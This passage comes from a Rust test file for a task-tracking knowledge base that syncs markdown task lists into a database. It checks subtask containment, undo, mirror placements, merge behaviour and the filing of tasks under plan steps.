        // The containment row follows the edge: the frontier, `jkb tree` and `jkb ls` read it.
        assert_eq!(
            container_of(&db, child.2),
            Some(item_of(&db, parent.2)),
            "round {round}: the child is contained by its new parent"
        );
        assert_eq!(
            container_of(&db, parent.2),
            Some(inbox(&db)),
            "round {round}: the old container is gone, for the top-level line's default step"
        );
    }
}

/// Repo `t`'s Open work › Inbox step, which the tests' mounts are mapped to.
fn inbox(db: &Db) -> jkb_types::ItemId {
    db.read(|conn| item::id_for_uid(conn, &plan::triage_step_uid("t")))
        .unwrap()
        .expect("the Inbox")
}

/// The item bound to `uri`.
fn item_of(db: &Db, uri: &str) -> jkb_types::ItemId {
    let uri = uri.to_owned();
    db.read(move |conn| binding::item_for_uri(conn, &uri))
        .unwrap()
        .expect("a bound item")
}

/// The item containing the item bound to `uri`, from its containment row.
fn container_of(db: &Db, uri: &str) -> Option<jkb_types::ItemId> {
    let id = item_of(db, uri);
    db.read(move |conn| jkb_core::containment::parent(conn, id))
        .unwrap()
}

/// The uids `jkb task next` would offer, across every namespace.
fn ready_uids(db: &Db) -> Vec<String> {
    db.read(|conn| task::ready(conn, jkb_core::query::Query::default()))
        .unwrap()
        .into_iter()
        .map(|r| r.uid)
        .collect()
}

/// A subtask written by indentation holds its parent off the frontier until it is done, like one
/// made with `jkb task add --under`: the frontier reads the containment row, and the import used to
/// write only the `parent_of` edge.
#[test]
fn a_file_subtask_holds_its_parent_off_the_frontier_until_done() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n  - [ ] Write it ^write\n  - [ ] Test it ^test\n",
    )
    .unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let (ship, write, test) = (
        format!("{uri}#ship"),
        format!("{uri}#write"),
        format!("{uri}#test"),
    );
    let ready = ready_uids(&db);
    assert!(!ready.contains(&ship), "{ready:?}");
    assert!(ready.contains(&write) && ready.contains(&test), "{ready:?}");
    // Positioned in file order among the parent's children.
    let ship_id = item_of(&db, &ship);
    let children = db
        .read(move |conn| jkb_core::containment::children(conn, ship_id))
        .unwrap();
    assert_eq!(children, [item_of(&db, &write), item_of(&db, &test)]);

    // One child done is not enough; both are.
    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n  - [x] Write it ^write\n  - [ ] Test it ^test\n",
    )
    .unwrap();
    sync(&db, "docs/plan").unwrap();
    assert!(!ready_uids(&db).contains(&ship));
    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n  - [x] Write it ^write\n  - [x] Test it ^test\n",
    )
    .unwrap();
    sync(&db, "docs/plan").unwrap();
    assert!(ready_uids(&db).contains(&ship), "{:?}", ready_uids(&db));
}

/// Out-denting a subtask drops its containment row with its edge, and `jkb undo` of that import
/// puts both back: the row is journalled like the edge.
#[test]
fn an_outdent_drops_the_container_and_undo_restores_it() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n  - [ ] Write it ^write\n",
    )
    .unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let (ship, write) = (format!("{uri}#ship"), format!("{uri}#write"));
    assert_eq!(container_of(&db, &write), Some(item_of(&db, &ship)));

    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n- [ ] Write it ^write\n",
    )
    .unwrap();
    sync(&db, "docs/plan").unwrap();
    assert!(!has_parent_edge(&db, &ship, &write));
    assert_eq!(container_of(&db, &write), Some(inbox(&db)));
    assert!(ready_uids(&db).contains(&ship));

    db.write_txn("t", jkb_core::undo::undo_last).unwrap();
    assert!(has_parent_edge(&db, &ship, &write));
    assert_eq!(container_of(&db, &write), Some(item_of(&db, &ship)));
    assert!(!ready_uids(&db).contains(&ship));
}

/// A subtask whose line is deleted is cancelled and leaves its parent's containment with the
/// `parent_of` edge the import drops, so its parent no longer lists it.
#[test]
fn a_deleted_subtask_line_leaves_its_parent() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n  - [ ] Write it ^write\n",
    )
    .unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let (ship, write) = (format!("{uri}#ship"), format!("{uri}#write"));
    let write_id = item_of(&db, &write);

    fs::write(&file, "## Work\n- [ ] Ship it ^ship\n").unwrap();
    sync(&db, "docs/plan").unwrap();
    assert_eq!(kb_status(&db, &write).as_deref(), Some("cancelled"));
    assert_eq!(
        db.read(move |conn| jkb_core::containment::parent(conn, write_id))
            .unwrap(),
        None
    );
    assert!(ready_uids(&db).contains(&ship));
}

/// A parent whose line is deleted is cancelled, and its open subtask must not stay contained by it:
/// every listing hides a cancelled item, so the child would be reachable nowhere. The `parent_of`
/// edge goes with the row, and `jkb undo` of the import brings both back.
#[test]
fn a_deleted_parent_line_releases_its_open_subtask() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n  - [ ] Write it ^write\n",
    )
    .unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let (ship, write) = (format!("{uri}#ship"), format!("{uri}#write"));
    let (ship_id, write_id) = (item_of(&db, &ship), item_of(&db, &write));
    let section = db
        .read(move |conn| {
            Ok(conn.query_row(
                "SELECT namespace_id FROM placements WHERE item_id = ?1 AND role = 'primary'",
                [write_id.get()],
                |r| r.get::<_, i64>(0),
            )?)
        })
        .map(jkb_types::NamespaceId::new)
        .unwrap();
    let listed = || {
        db.read(move |conn| jkb_core::placement::items_directly_in(conn, section))
            .unwrap()
    };
    let parent_edge = || {
        db.read(move |conn| {
            jkb_core::edge::edges_from(conn, ship_id, jkb_types::EdgeType::ParentOf)
        })
        .unwrap()
        .contains(&write_id)
    };
    assert!(!listed().contains(&write_id));

    fs::write(&file, "## Work\n- [ ] Write it ^write\n").unwrap();
    sync(&db, "docs/plan").unwrap();
    assert_eq!(kb_status(&db, &ship).as_deref(), Some("cancelled"));
    assert_eq!(container_of(&db, &write), Some(inbox(&db)));
    assert!(listed().contains(&write_id), "{:?}", listed());
    assert!(
        !parent_edge(),
        "the cancelled parent's edge went with the row"
    );
    let again = sync(&db, "docs/plan").unwrap();
    assert_eq!(again.count(Outcome::UpToDate), 1, "{:?}", again.results);

    db.write_txn("t", jkb_core::undo::undo_last).unwrap();
    assert!(parent_edge());
    assert_eq!(container_of(&db, &write), Some(ship_id));
}

/// A task whose line is deleted keeps its dependencies (D25): reopened, it still waits on the task
/// it needed, rather than landing on the frontier ahead of it.
#[test]
fn a_deleted_dependents_line_keeps_its_dependency() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n- [ ] Write it needs:^ship ^write\n",
    )
    .unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let (ship, write) = (format!("{uri}#ship"), format!("{uri}#write"));
    let write_id = item_of(&db, &write);

    fs::write(&file, "## Work\n- [ ] Ship it ^ship\n").unwrap();
    sync(&db, "docs/plan").unwrap();
    assert_eq!(kb_status(&db, &write).as_deref(), Some("cancelled"));
    db.write_txn("t", move |conn, meta| {
        task::set_status(conn, meta, write_id, jkb_types::TaskStatus::Open)
    })
    .unwrap();
    let ready = ready_uids(&db);
    assert!(ready.contains(&ship), "{ready:?}");
    assert!(!ready.contains(&write), "still waits on ^ship: {ready:?}");
}

/// An import that changes nothing about a task's parent journals no containment write, so a sync
/// of an unrelated edit does not grow the changelog by a row per subtask.
#[test]
fn an_unrelated_edit_rewrites_no_containment_row() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n  - [ ] Write it ^write\n",
    )
    .unwrap();
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let containment_entries = || -> i64 {
        db.read(|conn| {
            Ok(conn.query_row(
                "SELECT count(*) FROM changelog WHERE entity_type = 'containment'",
                [],
                |r| r.get(0),
            )?)
        })
        .unwrap()
    };
    let before = containment_entries();
    // The Open work plan and its Inbox step, each new task filed in the Inbox, and the child moved
    // under its parent.
    assert_eq!(before, 5);
    fs::write(
        &file,
        "## Work\n- [ ] Ship it now ^ship\n  - [ ] Write it ^write\n",
    )
    .unwrap();
    sync(&db, "docs/plan").unwrap();
    assert_eq!(containment_entries(), before);
}

// ---------------------------------------------------------------------------------------------
// The `tasks/**` mirror derivation.
// ---------------------------------------------------------------------------------------------

/// Make every `tasks/…` mirror placement fail, as a contended or broken database would, until
/// [`allow_mirrors`] lifts it. A trigger rather than a contrived namespace: the failure has to be
/// transient, or there is no retry to observe.
fn refuse_mirrors(db: &Db) {
    db.write_txn("t", |conn, _meta| {
        conn.execute_batch(
            "CREATE TRIGGER refuse_mirrors BEFORE INSERT ON placements
             WHEN (SELECT path FROM namespaces WHERE id = NEW.namespace_id) LIKE 'tasks/%'
             BEGIN SELECT RAISE(ABORT, 'mirror placement refused by the test'); END;",
        )?;
        Ok(())
    })
    .unwrap();
}

fn allow_mirrors(db: &Db) {
    db.write_txn("t", |conn, _meta| {
        conn.execute_batch("DROP TRIGGER refuse_mirrors")?;
        Ok(())
    })
    .unwrap();
}

/// Tasks that have a `tasks/…` placement, of those the KB holds.
fn mirrored_task_count(db: &Db) -> i64 {
    db.read(|conn| {
        Ok(conn.query_row(
            "SELECT count(DISTINCT p.item_id) FROM placements p
             JOIN items i ON i.id = p.item_id
             JOIN namespaces n ON n.id = p.namespace_id
             WHERE i.kind = 'task' AND n.path LIKE 'tasks/%'",
            [],
            |r| r.get(0),
        )?)
    })
    .unwrap()
}

/// A failed mirror derivation is one file's result, not the pass's.
///
/// It used to be a trailing transaction after every file had committed, propagated with `?`, so
/// its failure threw away the whole report — every other file's refusal, conflict and policy
/// resolution — which is what the watcher and `jkb sync` exist to say.
#[test]
fn a_failed_mirror_derivation_is_a_file_result_not_a_lost_report() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    fs::write(&tasks, TASKS_MD).unwrap();
    let readme = dir.path().join("notes.md");
    fs::write(&readme, "## Notes\n\n- [ ] Write the notes ^notes\n").unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    refuse_mirrors(&db);

    let report = match sync(&db, "docs/plan") {
        Ok(report) => report,
        Err(e) => panic!("a failed mirror derivation discarded the whole report: {e}"),
    };
    let failed: Vec<_> = report.failed().into_iter().map(|(p, _)| p).collect();
    assert_eq!(
        failed.len(),
        2,
        "each importing file should report its own failure: {:?}",
        report.results
    );
    // The import and its mirrors are one transaction, so the failure left nothing half-done: no
    // unmirrored task, and a journal that says so rather than `ok`.
    assert_eq!(
        task_count(&db),
        0,
        "the import must roll back with its mirrors"
    );
    assert_eq!(
        journal(&db, &uri_for(&tasks)).map(|(status, _)| status),
        Some("needs_attention".to_owned()),
        "the failure must be visible to `jkb doctor`"
    );
}

/// The retry after a failed mirror derivation derives it.
///
/// With the derivation after the per-file commits, its failure left the imported tasks unmirrored
/// while their files read as settled, so the retry found every file up to date, never ran the
/// derivation, and `jkb task next` — scoped to `tasks/**` — never saw the work.
#[test]
fn the_retry_after_a_failed_mirror_derivation_mirrors_the_import() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    fs::write(&tasks, TASKS_MD).unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    refuse_mirrors(&db);
    // Whatever the failed pass returns, the next one must finish the work.
    let _ = sync(&db, "docs/plan");
    allow_mirrors(&db);

    let report = sync(&db, "docs/plan").unwrap();
    assert!(
        report.failed().is_empty(),
        "the retry failed: {:?}",
        report.failed()
    );
    assert_eq!(task_count(&db), 3, "the retry should hold the file's tasks");
    assert_eq!(
        mirrored_task_count(&db),
        3,
        "every imported task needs its `tasks/…` mirror after the retry"
    );
}

/// A file's import derives only its OWN tasks' mirrors, so an unrelated task whose mirror cannot
/// be derived does not block it — and `jkb task mirror` still repairs every task.
///
/// The import ran the global `ensure_all_mirrors`, a scan of every task in the database once per
/// importing file, inside that file's transaction: one task anywhere whose mirror placement failed
/// rolled back every import, on every pass, until someone found it.
#[test]
fn an_import_mirrors_only_its_own_tasks() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    fs::write(&tasks, TASKS_MD).unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    // A task bound to no file, homed outside `tasks/`, whose mirror is missing and cannot be placed.
    db.write_txn("t", |conn, meta| {
        let mut new = task::NewTask::new("task:stray", "A task no file declares", jkb_core::task::Under::inbox_of("t"));
        new.home = "elsewhere/stray".to_owned();
        task::create(conn, meta, &new)?;
        conn.execute_batch(
            "DELETE FROM placements WHERE namespace_id =
                 (SELECT id FROM namespaces WHERE path = 'tasks/elsewhere/stray');
             CREATE TRIGGER refuse_stray_mirror BEFORE INSERT ON placements
             WHEN (SELECT path FROM namespaces WHERE id = NEW.namespace_id) = 'tasks/elsewhere/stray'
             BEGIN SELECT RAISE(ABORT, 'the stray task cannot be mirrored'); END;",
        )?;
        Ok(())
    })
    .unwrap();
    assert_eq!(
        mirrored_task_count(&db),
        0,
        "the stray task starts unmirrored"
    );

    let report = sync(&db, "docs/plan").unwrap();
    assert!(
        report.failed().is_empty(),
        "an unrelated task blocked the import: {:?}",
        report.failed()
    );
    assert_eq!(
        mirrored_task_count(&db),
        3,
        "the file's own tasks are mirrored, and only they"
    );

    // The global repair still covers every task.
    let added = db
        .write_txn("t", |conn, meta| {
            conn.execute_batch("DROP TRIGGER refuse_stray_mirror")?;
            task::ensure_all_mirrors(conn, meta)
        })
        .unwrap();
    assert_eq!(
        added, 1,
        "`jkb task mirror` must still reach the stray task"
    );
    assert_eq!(mirrored_task_count(&db), 4);
}

// ---------------------------------------------------------------------------------------------
// `+ns` mirrors a file stops declaring.
// ---------------------------------------------------------------------------------------------

/// Every namespace path the item with `uid` is placed in as a reference (a mirror), sorted.
fn reference_paths(db: &Db, uid: &str) -> Vec<String> {
    let uid = uid.to_owned();
    db.read(move |conn| {
        let mut stmt = conn.prepare(
            "SELECT n.path FROM placements p
             JOIN items i ON i.id = p.item_id
             JOIN namespaces n ON n.id = p.namespace_id
             WHERE i.uid = ?1 AND p.role = 'reference' ORDER BY n.path",
        )?;
        let rows = stmt.query_map([uid], |r| r.get::<_, String>(0))?;
        Ok(rows.collect::<rusqlite::Result<Vec<_>>>()?)
    })
    .unwrap()
}

const MIRRORED_MD: &str = "\
## Backend
- [ ] Set up CI +repos/app +repos/web ^setup
- [ ] Fix flaky test ^fix
";

/// Deleting a `+ns` mirror from a line removes the placement, rather than the next render
/// writing it straight back over the edit.
#[test]
fn a_mirror_deleted_from_the_file_stays_deleted() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, MIRRORED_MD).unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let setup = format!("{}#setup", uri_for(&file));
    let before = reference_paths(&db, &setup);
    assert!(
        before.contains(&"repos/app".to_owned()) && before.contains(&"repos/web".to_owned()),
        "both declared mirrors are placed: {before:?}"
    );
    assert!(
        before.iter().any(|p| p.starts_with("tasks/")),
        "the derived `tasks/…` mirror exists: {before:?}"
    );

    let edited = MIRRORED_MD.replace(" +repos/web", "");
    fs::write(&file, &edited).unwrap();
    sync(&db, "docs/plan").unwrap();

    let after = reference_paths(&db, &setup);
    assert!(
        !after.contains(&"repos/web".to_owned()),
        "the mirror the file dropped must be unplaced: {after:?}"
    );
    assert!(after.contains(&"repos/app".to_owned()), "{after:?}");
    assert!(
        after.iter().any(|p| p.starts_with("tasks/")),
        "the derived `tasks/…` mirror is not the file's to remove: {after:?}"
    );
    assert_eq!(
        fs::read_to_string(&file).unwrap(),
        edited,
        "the edit survives"
    );

    // And it stays settled: the next pass neither re-adds the mirror nor rewrites the file.
    sync(&db, "docs/plan").unwrap();
    assert_eq!(fs::read_to_string(&file).unwrap(), edited);
    assert!(!reference_paths(&db, &setup).contains(&"repos/web".to_owned()));
}

/// The three-way `Merged` arm applies the same rule: a mirror the disk dropped is removed while
/// a disjoint KB edit to another task is merged in.
#[test]
fn a_mirror_deleted_from_the_file_stays_deleted_through_a_merge() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, MIRRORED_MD).unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let setup = format!("{}#setup", uri_for(&file));
    let fix = format!("{}#fix", uri_for(&file));

    // KB side: complete the other task. Disk side: drop one mirror from `setup`.
    db.write_txn("cli", move |conn, meta| {
        let id = jkb_core::item::id_for_uid(conn, &fix)?.expect("fix exists");
        task::set_status(conn, meta, id, jkb_types::TaskStatus::Done)
    })
    .unwrap();
    fs::write(&file, MIRRORED_MD.replace(" +repos/web", "")).unwrap();

    let report = sync(&db, "docs/plan").unwrap();
    assert!(
        report
            .results
            .iter()
            .any(|r| matches!(r.outcome, Outcome::Merged)),
        "expected a three-way merge: {:?}",
        report.results
    );
    let after = reference_paths(&db, &setup);
    assert!(!after.contains(&"repos/web".to_owned()), "{after:?}");
    assert!(after.contains(&"repos/app".to_owned()), "{after:?}");
    let text = fs::read_to_string(&file).unwrap();
    assert!(!text.contains("+repos/web"), "{text}");
    assert!(text.contains("- [x] Fix flaky test"), "{text}");
}

/// The converse of the test above: a mirror ADDED in the KB survives a three-way merge with a
/// disk edit to a different task. The merge takes `setup` from the KB side only because its
/// `Sig` differs from base there — the mirror is the only difference — and `apply_doc` must then
/// see the KB's mirror in the merged doc as declared rather than remove it as dropped.
#[test]
fn a_mirror_added_in_the_kb_survives_a_merge_with_a_disk_edit() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, MIRRORED_MD).unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let setup = format!("{}#setup", uri_for(&file));
    let fix = format!("{}#fix", uri_for(&file));
    assert!(!reference_paths(&db, &setup).contains(&"repos/extra".to_owned()));

    // KB side: add a `+ns` mirror to `setup` as a real placement write. Disk side: retitle `fix`.
    let placed = setup.clone();
    db.write_txn("cli", move |conn, meta| {
        let id = item::id_for_uid(conn, &placed)?.expect("setup exists");
        let mns = ns::ensure(conn, meta, "repos/extra")?;
        jkb_core::placement::place(conn, meta, id, mns, jkb_types::PlacementRole::Reference, 0)
    })
    .unwrap();
    fs::write(
        &file,
        MIRRORED_MD.replace("Fix flaky test ^fix", "Fix the flaky test ^fix"),
    )
    .unwrap();

    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        report.count(Outcome::Merged),
        1,
        "expected a three-way merge: {:?}",
        report.results
    );

    // The KB's mirror survived in the KB…
    let after = reference_paths(&db, &setup);
    assert!(
        after.contains(&"repos/extra".to_owned()),
        "the KB-added mirror must survive the merge: {after:?}"
    );
    assert!(after.contains(&"repos/app".to_owned()), "{after:?}");
    assert!(after.contains(&"repos/web".to_owned()), "{after:?}");
    // …and the file now shows it on `setup`'s line, beside the disk's edit to `fix`.
    let text = fs::read_to_string(&file).unwrap();
    let setup_line = text
        .lines()
        .find(|l| l.ends_with("^setup"))
        .unwrap_or_else(|| panic!("setup's line is gone: {text}"));
    assert!(setup_line.contains("+repos/extra"), "{text}");
    assert!(text.contains("- [ ] Fix the flaky test ^fix"), "{text}");
    // The disk's edit to `fix` is in the KB.
    assert_eq!(
        content_for(&db, &fix).as_deref(),
        Some("Fix the flaky test")
    );

    // And it settles: the next pass is a no-op that keeps the mirror.
    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::UpToDate), 1);
    assert!(reference_paths(&db, &setup).contains(&"repos/extra".to_owned()));
}

/// A format that never writes mirrors cannot remove one by omission: a `document` file's item
/// keeps a placement made in the KB across an import of a disk edit.
#[test]
fn a_document_import_leaves_the_items_mirrors_alone() {
    let dir = real_tempdir();
    let file = dir.path().join("README.md");
    fs::write(&file, "hello").unwrap();
    let uri = uri_for(&file);

    let db = Db::open_in_memory().unwrap();
    mount_dir(
        &db,
        "docs/repo",
        dir.path(),
        SyncMode::Bidirectional,
        "document",
        Some("**/*.md"),
        None,
        ConflictPolicy::Manual,
    );
    sync(&db, "docs/repo").unwrap();
    let placed_uri = uri.clone();
    db.write_txn("cli", move |conn, meta| {
        let id = binding::item_for_uri(conn, &placed_uri)?.expect("bound");
        let mns = ns::ensure(conn, meta, "references/readmes")?;
        jkb_core::placement::place(conn, meta, id, mns, jkb_types::PlacementRole::Reference, 0)
    })
    .unwrap();

    fs::write(&file, "hello, edited").unwrap();
    sync(&db, "docs/repo").unwrap();
    assert_eq!(content_for(&db, &uri).as_deref(), Some("hello, edited"));
    let still = db
        .read(move |conn| {
            let id = binding::item_for_uri(conn, &uri)?.expect("bound");
            Ok(conn.query_row(
                "SELECT count(*) FROM placements p JOIN namespaces n ON n.id = p.namespace_id
                 WHERE p.item_id = ?1 AND p.role = 'reference' AND n.path = 'references/readmes'",
                [id.get()],
                |r| r.get::<_, i64>(0),
            )?)
        })
        .unwrap();
    assert_eq!(
        still, 1,
        "a document import must not unplace the item's mirror"
    );
}

/// The converse of the sweep above: a **bound** file replaced by a directory keeps its flag. The KB
/// still holds the file's item, so the refusal is reported rather than settled away.
#[test]
fn a_bound_file_replaced_by_a_directory_stays_flagged() {
    let dir = real_tempdir();
    let file = dir.path().join("notes.md");
    fs::write(&file, "a note").unwrap();
    let db = Db::open_in_memory().unwrap();
    mount_dir(
        &db,
        "docs/repo",
        dir.path(),
        SyncMode::Bidirectional,
        "document",
        None,
        None,
        ConflictPolicy::Manual,
    );
    assert_eq!(sync(&db, "docs/repo").unwrap().count(Outcome::Created), 1);
    fs::remove_file(&file).unwrap();
    fs::create_dir(&file).unwrap();
    for pass in 0..2 {
        let report = sync(&db, "docs/repo").unwrap();
        assert_eq!(report.count(Outcome::Failed), 1, "pass {pass}: {report:?}");
        assert_eq!(
            journal(&db, &uri_for(&file)).unwrap().0,
            "needs_attention",
            "pass {pass}"
        );
    }
    assert_eq!(content_for(&db, &uri_for(&file)).as_deref(), Some("a note"));
}

/// A `+ns` mirror whose namespace differs from the internal `tasks/…` index only in case is a
/// user's mirror, rendered into the file: the exclusion is case-exact, as `n.path != 'tasks'` is.
#[test]
fn a_mirror_to_a_case_variant_of_tasks_is_rendered() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, MIRRORED_MD).unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let setup = format!("{}#setup", uri_for(&file));
    db.write_txn("cli", move |conn, meta| {
        let id = item::id_for_uid(conn, &setup)?.expect("setup exists");
        let mns = ns::ensure(conn, meta, "Tasks/later")?;
        jkb_core::placement::place(conn, meta, id, mns, jkb_types::PlacementRole::Reference, 0)
    })
    .unwrap();
    sync(&db, "docs/plan").unwrap();

    let text = fs::read_to_string(&file).unwrap();
    let setup_line = text
        .lines()
        .find(|l| l.ends_with("^setup"))
        .unwrap_or_else(|| panic!("setup's line is gone: {text}"));
    assert!(setup_line.contains("+Tasks/later"), "{text}");
}

/// Two tasks files whose names differ only in case (a case-sensitive filesystem) each keep their
/// own tasks: gathering `tasks.md`'s bindings must not take `Tasks.md`'s, which the reconcile would
/// then cancel as tasks the file no longer holds.
#[test]
fn tasks_files_differing_only_in_case_keep_their_own_tasks() {
    let dir = real_tempdir();
    let upper = dir.path().join("Tasks.md");
    let lower = dir.path().join("tasks.md");
    fs::write(&upper, "## A\n- [ ] Upper task ^up\n").unwrap();
    if lower.exists() {
        return; // a case-insensitive filesystem: the two names are one file
    }
    fs::write(&lower, "## A\n- [ ] Lower task ^low\n").unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    for _ in 0..2 {
        let report = sync(&db, "docs/plan").unwrap();
        assert_eq!(report.count(Outcome::Failed), 0, "{:?}", report.results);
    }
    for (uid, path) in [("up", &upper), ("low", &lower)] {
        let uri = format!("{}#{uid}", uri_for(path));
        assert_eq!(status_of(&db, &uri).as_deref(), Some("open"), "{uri}");
    }
    assert!(fs::read_to_string(&upper)
        .unwrap()
        .contains("Upper task ^up"));
    assert!(fs::read_to_string(&lower)
        .unwrap()
        .contains("Lower task ^low"));
}

// ---- every file task is filed under a plan step -------------------------------------------------

/// The uid of what contains the task bound to `uri`.
fn container_uid(db: &Db, uri: &str) -> Option<String> {
    let id = item_of(db, uri);
    db.read(move |conn| {
        Ok(match jkb_core::containment::parent(conn, id)? {
            Some(p) => item::get(conn, p)?.map(|m| m.uid),
            None => None,
        })
    })
    .unwrap()
}

fn unplanned(db: &Db) -> Vec<String> {
    db.read(plan::unplanned)
        .unwrap()
        .into_iter()
        .map(|t| t.uid)
        .collect()
}

/// A plan step of a new design in repo `app`, by uid.
fn app_step(db: &Db, title: &str) -> String {
    let title = title.to_owned();
    db.write_txn("t", move |conn, meta| {
        let d = jkb_core::design::create(
            conn,
            meta,
            "app",
            &title,
            "",
            &jkb_core::design::Author::operator(),
        )?
        .uid;
        let p = plan::create(conn, meta, &d, &title, &["one".to_owned()])?;
        Ok(p.steps[0].uid.clone())
    })
    .unwrap()
}

/// A `tasks` mount at `repos/app` over a fresh directory holding `tasks.md` with `body`.
fn app_repo(body: &str) -> (tempfile::TempDir, Db, std::path::PathBuf) {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, body).unwrap();
    let db = Db::open_in_memory().unwrap();
    mount_dir(
        &db,
        "repos/app",
        dir.path(),
        SyncMode::Bidirectional,
        "tasks",
        Some("**/*.md"),
        None,
        ConflictPolicy::Manual,
    );
    (dir, db, file)
}

/// Tests 16 and 17: a new tasks.md in repo `app` files its top-level lines in `app`'s Open work ›
/// Inbox and its indented lines under their file parents, leaving nothing unplanned; an outdented
/// child goes back to the Inbox rather than loose.
#[test]
fn a_new_tasks_file_files_its_top_lines_in_the_repos_inbox() {
    let (_dir, db, file) = app_repo("## Work\n- [ ] Ship it ^ship\n  - [ ] Write it ^write\n");
    sync(&db, "repos/app").unwrap();
    let uri = uri_for(&file);
    let (ship, write) = (format!("{uri}#ship"), format!("{uri}#write"));
    assert_eq!(container_uid(&db, &ship).as_deref(), Some("step:inbox@app"));
    assert_eq!(container_of(&db, &write), Some(item_of(&db, &ship)));
    assert!(unplanned(&db).is_empty(), "{:?}", unplanned(&db));

    fs::write(
        &file,
        "## Work\n- [ ] Ship it ^ship\n- [ ] Write it ^write\n",
    )
    .unwrap();
    sync(&db, "repos/app").unwrap();
    assert_eq!(
        container_uid(&db, &write).as_deref(),
        Some("step:inbox@app")
    );
    assert!(!has_parent_edge(&db, &ship, &write));
    assert!(unplanned(&db).is_empty());
}

/// Tests 18 and 19: a top-level line moved to a real step stays there through the next import,
/// and a line left loose by a build before the guard is adopted into the Inbox by the next one.
#[test]
fn a_moved_top_line_stays_and_a_loose_one_is_adopted() {
    let (_dir, db, file) = app_repo("## Work\n- [ ] Ship it ^ship\n- [ ] Loose ^loose\n");
    sync(&db, "repos/app").unwrap();
    let uri = uri_for(&file);
    let (ship, loose) = (format!("{uri}#ship"), format!("{uri}#loose"));
    let step = app_step(&db, "Real");
    let (ship_id, step_id) = (item_of(&db, &ship), {
        let s = step.clone();
        db.read(move |c| item::id_for_uid(c, &s)).unwrap().unwrap()
    });
    db.write_txn("t", move |c, m| task::move_under(c, m, ship_id, step_id))
        .unwrap();
    // Loose, as a pre-guard build left a line: no container, no edge.
    let loose_id = item_of(&db, &loose);
    db.write_txn("t", move |c, m| {
        let inbox = jkb_core::containment::parent(c, loose_id)?.unwrap();
        jkb_core::edge::unlink(c, m, inbox, loose_id, jkb_types::EdgeType::ParentOf)?;
        jkb_core::containment::uncontain(c, m, loose_id)?;
        Ok(())
    })
    .unwrap();
    assert_eq!(unplanned(&db), std::slice::from_ref(&loose));

    fs::write(
        &file,
        "## Work\n- [ ] Ship it now ^ship\n- [ ] Loose ^loose\n",
    )
    .unwrap();
    sync(&db, "repos/app").unwrap();
    assert_eq!(container_uid(&db, &ship).as_deref(), Some(step.as_str()));
    assert_eq!(
        container_uid(&db, &loose).as_deref(),
        Some("step:inbox@app")
    );
    assert!(unplanned(&db).is_empty());
}

/// A done line moved by hand to a step of a design that is then retired stays under that step
/// when another line of the file is edited: it is still in its design's plan (restoring the design
/// brings it back), not a loose line to re-file in the Inbox.
#[test]
fn a_line_under_a_retired_designs_step_stays_through_an_import() {
    let (_dir, db, file) = app_repo("## Work\n- [x] Shipped ^shipped\n- [ ] Other ^other\n");
    sync(&db, "repos/app").unwrap();
    let uri = uri_for(&file);
    let shipped = format!("{uri}#shipped");
